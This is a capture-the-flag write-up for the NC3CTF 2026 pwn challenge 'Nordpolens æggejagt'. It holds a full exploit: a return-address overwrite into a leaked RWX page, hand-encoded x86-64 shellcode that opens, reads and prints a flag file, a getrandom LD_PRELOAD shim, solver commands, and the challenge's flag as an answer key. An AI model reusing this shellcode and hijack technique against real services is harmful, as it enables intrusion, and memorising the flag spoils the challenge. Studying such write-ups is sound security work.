# Nordpolens æggejagt — writeup

| | |
| --- | --- |
| CTF | NC3CTF 2026 |
| CTFd id | 25 |
| Category | Pwn (tag hard) |
| Difficulty | hard |
| Points | 834 (dynamic, first 10 solves) |
| Flag | `NC3{en_dygtig_aeggejaeger_finder_sin_gave_paa_heapen}` |
| Service | `aeggejagt`, ELF64 non-PIE, dynamically linked, not stripped, served by `socat TCP-LISTEN:1337,reuseaddr,fork EXEC:/home/ctf/aeggejagt,stderr` behind TLS |
| Flag file on target | `/opt/julemanden/hemmelige-gaver/nordpol/flag.txt` |

## What the service does

`main` at `0x401683` runs this sequence on every connection:

1. `setvbuf` unbuffered on stdin, stdout and stderr.
2. `banner()` at `0x4011ff` prints five `puts` lines, ending with
   `Giv din gave til nissen (max 192 bytes):`.
3. `region = mmap(0, 0x1000, PROT_READ|PROT_WRITE|PROT_EXEC, MAP_PRIVATE|MAP_ANONYMOUS, -1, 0)`
   — one **RWX** page (confirmed with `strace`).
4. A fill loop at `0x401740` writes `region[i] = (7*i + 19) & 0xff` for `i` in `[0, 0xfff]`.
   Because the byte value depends only on `i mod 256`, the page contains only 256 distinct
   instruction slides; which one you execute is fixed by the offset you return into.
5. `printf("Nisselandskabet starter her: %p\n", region)` — the page base is leaked per
   connection, so ASLR is not a problem.
6. `getrandom(&u64, 8, 0)` at `0x4017ae`, then at `0x4017cd`:
   `mul 0x8fae0ebb9902bc71` keeping the **high** 64 bits (`mul` writes the high half to
   `rdx`, which is what the code keeps), `shr $0xb`, `imul $0xe41`, subtract from the
   original value and add `0x100`. The whole sequence is a division-by-constant, so the
   result is simply
   ```
   slot = seed % 0xe41 + 0x100        # 3649 equally likely slots in [0x100, 0xf41)
   ```
   Verified in gdb: seed `0x12345` → slot `0x731`, seed `0xdeadbeef` → slot `0x921`.
7. `read(0, region + slot, 0xc0)` — our 192-byte **gift** lands at that random slot.
8. `julefred()` at `0x401261` installs `sigaction(31=SIGSYS, 0x401238)`, calls
   `prctl(PR_SET_NO_NEW_PRIVS)` and `prctl(PR_SET_SECCOMP, SECCOMP_MODE_FILTER, …)` with a
   22-entry BPF program whose default action is `RET 0` (ALLOW). The sandbox only names
   `access`, `newfstatat`, `read`, `write`, `open`, `openat`, `close`, `exit`,
   `exit_group` and `mmap` explicitly, and everything else falls through to ALLOW, so it is
   permissive and costs us nothing.
9. `collect_note()` at `0x40163f` prints `Skriv en lille hilsen på kortet:`, `fflush`es and
   then does **`read(0, rbp-0x8, 0x48)`** — 72 bytes into an 8-byte stack slot. That
   overwrites the saved `rbp` and then the saved return address. It then `close(0)`s stdin,
   which frees descriptor 0 for our `open`. `main` prints the two closing lines and returns.

So we get: a leaked RWX page whose contents we partly control, one 192-byte write at a
random offset inside it, and one return-address overwrite.

```c
card[ 0.. 7] = payload            // at rbp-0x8
card[ 8..15] = saved rbp          // doesn't matter
card[16..23] = return address     // -> region + entry
card[24..71] = unused
```

## The idea

Return into `region + entry`. The pattern bytes at that offset decode to a short
instruction stream that runs **forward** through the page — a slide. If the gift happens to
sit on the slide's path, execution walks off the pattern into our gift bytes. Fill the gift
with a NOP sled and put the shellcode at its tail, and any slide that enters the sled runs
the shellcode.

The gift is re-rolled per connection, but the entry offset is ours. Coverage per entry is
about 100 of the 3649 slots (~3%), so a single fixed entry wins after a mean of ~35
reconnections: reconnect until the roll lands inside the sled.

## Shellcode

Position-independent, 122 bytes with the 47-character target path, laid out inside the
192-byte gift as `[NOP sled][jmp][body][call][path][NUL]`:

```
eb <disp1>                jmp short to the body      disp1 = backStart - (sledLen+2)
5f                        pop  rdi                   -> rdi = &path (pushed by the call below)
4c 8d 67 <len+1>          lea  r12, [rdi+len+1]      -> read buffer, just past the path NUL
31 f6                     xor  esi, esi              -> O_RDONLY
31 c0                     xor  eax, eax
99                        cdq                        -> mode = 0
b8 02 00 00 00            mov  eax, 2                -> SYS_open
0f 05                     syscall                    -> fd (0, since collect_note closed stdin)
48 89 c7                  mov  rdi, rax              -> fd
4c 89 e6                  mov  rsi, r12              -> buffer
ba 78 00 00 00            mov  edx, 120
31 c0                     xor  eax, eax              -> SYS_read
0f 05                     syscall
48 89 c2                  mov  rdx, rax              -> n
bf 01 00 00 00            mov  edi, 1
b8 01 00 00 00            mov  eax, 1                -> SYS_write
0f 05                     syscall
b8 3c 00 00 00            mov  eax, 60               -> SYS_exit
bf 07 00 00 00            mov  edi, 7                -> exit status 7 marks a landed slide
0f 05                     syscall
e8 <disp2 rel32>          call back onto the pop rdi disp2 = (sledLen+2) - (backStart+5)
<path><NUL>
```

Three encodings cost real time and are worth remembering:

- `open` needs the path in **rdi**. An early version did `pop rsi` and passed the path as
  the flags argument.
- The read buffer must be parked in **r12** *before* `rdi` is reused for the fd, otherwise
  the address of the path is lost.
- `mov rsi, r12` encodes as **`4c 89 e6`**. `49 89 e6` and `49 8b ec` move other registers,
  which shows up as `read(fd, NULL, 120) = 0` in `strace`.

The `call`/`pop` pair makes the code relocatable: the `call` pushes the address of the byte
after it, which is where the inline path starts, and the first instruction pops it into
`rdi`.

## Offline oracle (this is what made the hunt fast)

Talking to the instance costs a reconnect per test, so build a byte-exact offline replay:

- `bin/aeggert -dump gift.bin -path <p>` writes the exact 192 gift bytes.
- `bin/aeggert-h <gift.bin> <slot> <entry>` (`tmp/aeggert-c/harness.c` + `tramp.S`, whose
  `jump_to(target, stack)` is `mov %rsi,%rsp; jmp *%rdi`) mmaps one RWX page, fills it with
  the `7i+19` pattern, copies the gift to `slot` and jumps to `entry`. It runs in
  milliseconds, so a full entry × slot coverage map is cheap.
- `bin/aeggert -local <binary> -covmap` measures the same coverage against the **real**
  binary, using the `exit(7)` marker as the hit signal, and `-slot` pins the roll through an
  `LD_PRELOAD` shim for `getrandom`.

The shim needs a version node, or glibc binds its own implementation and the slot stays
random:

```c
ssize_t egg_getrandom(void *buf, size_t buflen, unsigned int flags) { /* EGGSEED */ }
__asm__(".symver egg_getrandom,getrandom@GLIBC_2.25");
```

Two independent bugs had to die before the oracle agreed with the service: the shim was
unversioned (above), and the slot formula had a stray extra `>> 32`; `mul` keeps the high
half, so one `shr $0xb` is all there is.

## Running it

The instance speaks TLS 1.3 with no certificate verification. Go's `crypto/tls` can hang on
that handshake while `openssl s_client -quiet` gets the line protocol every time, so the
solver can drive `openssl` as its transport (`-openssl`).

```sh
set -a && . ./.env && set +a
./bin/ctf instance 25 create          # returns the same instance if one is live
H=$(./bin/ctf instance 25 create | grep -o '[a-z0-9-]*challs[^"]*' | head -1)

./bin/aeggert -host "$H" -openssl -entry 0x230 -tries 400 -parallel 16
# FLAG NC3{en_dygtig_aeggejaeger_finder_sin_gave_paa_heapen} (entry 0x230, try 108)

./bin/ctf submit 25 'NC3{en_dygtig_aeggejaeger_finder_sin_gave_paa_heapen}'
```

Entry `0x230` came out of the `-covmap` sweep (110 of 3649 slots). Any entry in
`0x200..0xe00` behaves the same, roughly 100 slots each; the win is a geometric trial, so
plan for a few hundred connections.

## Artifacts

- Solver and oracle: `challenges/Nordpolens_æggejagt/solver/aeggert/main.go` → `bin/aeggert`.
  Flags: `-host -local -openssl -preload -path -entry -slot -tries -covmap -estride
  -parallel -v -dump`.
- C harness: `challenges/Nordpolens_æggejagt/solver/{harness.c,harness2.c,tramp.S,fake.c}`.
- Extracted attachment: `challenges/Nordpolens_æggejagt/raw/pwn_nordpolens-aeggejagt/`.
- Working notes: `challenges/Nordpolens_aeggejagt/notes.md`.
- Build the Go tool from the `æ`-free mirror, because Go rejects `æ` in an import path:
  `cp "challenges/Nordpolens_æggejagt/solver/aeggert/main.go" tmp/aeggert/main.go && GOPROXY=off go build -o bin/aeggert ./tmp/aeggert`

## Worth knowing

- The `exit(7)` marker turns "did the slide land?" into a wait-status check, which is much
  cheaper than parsing the reply while sweeping.
- A NOP sled that fills the whole gift would be better than a tail sled, but the shellcode
  plus the 47-byte path needs 122 of the 192 bytes, so the sled is only ~70 bytes and the
  landing window is what it is.
- The seccomp filter never got in the way; `open`/`read`/`write`/`exit` are enough to read
  the flag and print it.
